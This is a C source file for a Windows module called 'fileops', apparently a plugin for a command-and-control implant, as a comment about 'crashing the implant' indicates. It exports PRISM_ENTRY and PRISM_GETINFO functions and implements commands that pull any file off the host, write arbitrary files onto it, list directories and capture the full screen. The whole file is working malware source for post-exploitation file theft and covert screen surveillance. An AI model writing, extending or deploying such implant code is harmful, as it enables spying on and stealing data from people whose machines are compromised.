#include "../module_interface.h"
// gdiplus.h was originally included here for the screenshot path, but the
// implementation only uses raw GDI (BITMAPFILEHEADER / BITMAPINFOHEADER +
// GetDIBits), and gdiplus.h is a C++-only header that breaks C compilation.
// Dropped. Screenshot path is identical — file format is uncompressed 24-bit
// BMP either way.

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "fileops",
    .description = "File operations: upload, download, list, screenshot"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

static DWORD do_download(const char* path, PBYTE* output, DWORD* output_len) {
    HANDLE hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        const char* err = "file not found";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    DWORD file_size = GetFileSize(hFile, NULL);
    // Prefix output with filename\0 then file data
    DWORD name_len = (DWORD)strlen(path) + 1;
    *output_len = name_len + file_size;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, path, name_len);

    DWORD bytes_read;
    ReadFile(hFile, *output + name_len, file_size, &bytes_read, NULL);
    CloseHandle(hFile);
    return MOD_SUCCESS;
}

static DWORD do_upload(PBYTE data, DWORD data_len, PBYTE* output, DWORD* output_len) {
    // Data format: <path>\0<file_contents>
    const char* path = (const char*)data;
    DWORD name_len = (DWORD)strlen(path) + 1;
    if (name_len >= data_len) {
        const char* err = "missing file data";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    PBYTE file_data = data + name_len;
    DWORD file_size = data_len - name_len;

    HANDLE hFile = CreateFileA(path, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        const char* err = "cannot create file";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    DWORD written;
    WriteFile(hFile, file_data, file_size, &written, NULL);
    CloseHandle(hFile);

    char result[256];
    int len = wsprintfA(result, "wrote %lu bytes to %s", written, path);
    *output_len = len;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}

static DWORD do_list(const char* path, PBYTE* output, DWORD* output_len) {
    char search[MAX_PATH];
    _snprintf(search, sizeof(search), "%s\\*", path);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search, &fd);
    if (hFind == INVALID_HANDLE_VALUE) {
        const char* err = "directory not found";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    DWORD capacity = 8192;
    char* buf = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, capacity);
    int pos = 0;

    do {
        const char* type = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ? "DIR " : "FILE";
        ULARGE_INTEGER size;
        size.LowPart = fd.nFileSizeLow;
        size.HighPart = fd.nFileSizeHigh;

        // Use _snprintf (CRT) — wsprintfA (USER32) does not support
        // %llu and will misread the 64-bit QuadPart, crashing the implant.
        pos += _snprintf(buf + pos, capacity - pos, "%s  %10llu  %s\r\n",
                         type, size.QuadPart, fd.cFileName);

        if (pos > (int)(capacity - 512)) {
            capacity *= 2;
            buf = (char*)HeapReAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, buf, capacity);
        }
    } while (FindNextFileA(hFind, &fd));

    FindClose(hFind);

    *output = (PBYTE)buf;
    *output_len = pos;
    return MOD_SUCCESS;
}

static DWORD do_screenshot(PBYTE* output, DWORD* output_len) {
    int width = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);

    HDC hScreen = GetDC(NULL);
    HDC hMem = CreateCompatibleDC(hScreen);
    HBITMAP hBmp = CreateCompatibleBitmap(hScreen, width, height);
    SelectObject(hMem, hBmp);
    BitBlt(hMem, 0, 0, width, height, hScreen, 0, 0, SRCCOPY);

    // Convert to BMP format in memory
    BITMAPINFOHEADER bi = { 0 };
    bi.biSize = sizeof(bi);
    bi.biWidth = width;
    bi.biHeight = -height; // top-down
    bi.biPlanes = 1;
    bi.biBitCount = 24;
    bi.biCompression = BI_RGB;

    DWORD row_size = ((width * 3 + 3) & ~3);
    DWORD pixel_size = row_size * height;

    BITMAPFILEHEADER bf = { 0 };
    bf.bfType = 0x4D42; // 'BM'
    bf.bfOffBits = sizeof(bf) + sizeof(bi);
    bf.bfSize = bf.bfOffBits + pixel_size;

    *output_len = bf.bfSize;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);

    memcpy(*output, &bf, sizeof(bf));
    memcpy(*output + sizeof(bf), &bi, sizeof(bi));
    GetDIBits(hMem, hBmp, 0, height, *output + bf.bfOffBits,
              (BITMAPINFO*)&bi, DIB_RGB_COLORS);

    DeleteObject(hBmp);
    DeleteDC(hMem);
    ReleaseDC(NULL, hScreen);

    return MOD_SUCCESS;
}

// Args: "<download|upload|list|screenshot> [args...]"
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <download|upload|list|screenshot> [path]";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char input[MAX_PATH * 2];
    DWORD copy_len = min(args_len, sizeof(input) - 1);
    memcpy(input, args, copy_len);
    input[copy_len] = '\0';

    char *cmd = strtok(input, " ");
    char *arg = strtok(NULL, "");

    if (_stricmp(cmd, "download") == 0 && arg)
        return do_download(arg, output, output_len);
    else if (_stricmp(cmd, "upload") == 0)
        return do_upload(args + (DWORD)(arg - input), args_len - (DWORD)(arg - input), output, output_len);
    else if (_stricmp(cmd, "list") == 0)
        return do_list(arg ? arg : ".", output, output_len);
    else if (_stricmp(cmd, "screenshot") == 0)
        return do_screenshot(output, output_len);

    const char* err = "unknown op";
    *output_len = (DWORD)strlen(err);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, err, *output_len);
    return MOD_ERROR;
}
